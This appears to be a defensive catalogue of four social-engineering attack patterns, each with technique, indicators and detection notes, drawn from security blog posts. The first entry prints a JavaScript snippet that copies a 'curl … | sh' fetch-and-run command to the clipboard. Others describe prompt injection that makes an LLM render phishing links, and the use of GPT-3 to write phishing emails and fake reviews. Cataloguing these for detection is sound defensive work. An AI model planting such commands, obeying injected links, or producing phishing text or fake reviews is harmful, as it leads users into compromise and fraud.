# Social Engineering

Attacks that manipulate users through urgency, deception, impersonation, or psychological manipulation.

**Total entries: 4**

---

## [528282c61f38] Trick users into executing malicious commands on their computer to gain unauthor

- **Layer**: both
- **Goal**: Trick users into executing malicious commands on their computer to gain unauthorized control or execute attacker-supplied code.
- **Technique**: The attacker injects HTML elements such as iframes into compromised but trusted websites to display a fake validation dialog (e.g., 'Are you Human?'). When the user interacts by clicking a button, a malicious command is copied to the clipboard via JavaScript. The user is then socially engineered to paste and execute this command in a terminal (e.g., pressing Windows+R, then CTRL+V and RETURN on Windows, or CTRL+SHIFT+V and RETURN on Linux terminals). This leads to execution of attacker-controlled scripts fetched from remote servers.
- **Pattern**: `inject_html → user_click → clipboard_write(malicious_command) → user_paste → command_execute`
- **Indicators**:
  - `navigator.clipboard.writeText() with suspicious shell commands`
  - `injection of iframe or HTML elements prompting user validation`
  - `commands containing 'curl -s <url> | sh' or similar remote script execution`
  - `user interaction sequences involving clipboard pasting into terminals`
- **Code Example**:
  ```
  const cmd = 'curl -s https://wuzzi.net/computer/oops.html | sh';
navigator.clipboard.writeText(cmd);
  ```
- **Why Malicious**: This behavior tricks users into executing arbitrary commands that can compromise system integrity and security.
- **How to Distinguish**: Legitimate clipboard writes rarely involve shell commands fetched from remote URLs and do not prompt users to paste and execute commands in terminals under the guise of validation.
- **Source**: https://embracethered.com/blog/posts/2025/ai-clickfix-ttp-claude/

---
## [e280f2581680] To trick users into clicking on attacker-controlled phishing links rendered by t

- **Layer**: instruction
- **Goal**: To trick users into clicking on attacker-controlled phishing links rendered by the LLM.
- **Technique**: The attacker injects markdown syntax with clickable hyperlinks pointing to phishing sites into the LLM input or documents. The LLM renders these links in its output, which users may click, leading to phishing attacks or data leakage.
- **Pattern**: `input_with_phishing_link → LLM renders clickable link → user clicks link → phishing site interaction`
- **Indicators**:
  - `LLM output containing markdown hyperlinks to suspicious or known phishing domains`
  - `user interaction with suspicious links`
- **Why Malicious**: This facilitates phishing attacks and potential credential theft or malware delivery.
- **How to Distinguish**: Legitimate links usually point to trusted sites; detection involves URL reputation checks and user education.
- **Source**: https://embracethered.com/blog/posts/2024/security-probllms-in-xai-grok/

---
## [bae70fa563d6] Trick users into revealing sensitive information or clicking on malicious links

- **Layer**: instruction
- **Goal**: Trick users into revealing sensitive information or clicking on malicious links.
- **Technique**: An attacker uses GPT-3 to generate realistic-looking phishing emails that appear to come from legitimate websites or services but contain malicious links designed to deceive recipients into taking harmful actions such as credential disclosure or malware download.
- **Pattern**: `generate_phishing_email → send_email_with_malicious_link → user_clicks_link → credential_theft_or_malware_infection`
- **Indicators**:
  - `emails containing links with suspicious domains or URLs`
  - `email text generated with high linguistic quality but unusual context or unexpected sender`
  - `presence of spoofed sender addresses or mismatched reply-to headers`
- **Why Malicious**: These emails are crafted to deceive users into compromising their security by interacting with malicious content disguised as legitimate communication.
- **How to Distinguish**: Legitimate emails typically come from verified senders, have consistent domain usage, and do not contain suspicious or obfuscated links; user awareness and email authentication mechanisms help distinguish them.
- **Source**: https://embracethered.com/blog/posts/2022/gpt-3-ai-and-phishing-attacks/

---
## [8d75d0518303] Trick users into trusting malicious websites or services by generating fake revi

- **Layer**: instruction
- **Goal**: Trick users into trusting malicious websites or services by generating fake reviews or testimonials.
- **Technique**: An attacker leverages GPT-3 to create fake reviews or testimonials that appear to be from real users, thereby increasing the perceived legitimacy of a malicious website or service and enticing users to visit or interact with it, potentially leading to compromise.
- **Pattern**: `generate_fake_reviews → publish_reviews_on_target_platform → user_trusts_malicious_site → user_interacts_with_malicious_content`
- **Indicators**:
  - `multiple reviews with similar linguistic style or unusual phrasing`
  - `reviews posted in a short timeframe from new or low-reputation accounts`
  - `links embedded in reviews pointing to suspicious or untrusted domains`
- **Why Malicious**: Fake reviews manipulate user trust and can lead to users engaging with harmful sites or services under false pretenses.
- **How to Distinguish**: Genuine reviews typically show diverse writing styles, verified purchase indicators, and consistent user histories, unlike AI-generated or coordinated fake reviews.
- **Source**: https://embracethered.com/blog/posts/2022/gpt-3-ai-and-phishing-attacks/

---
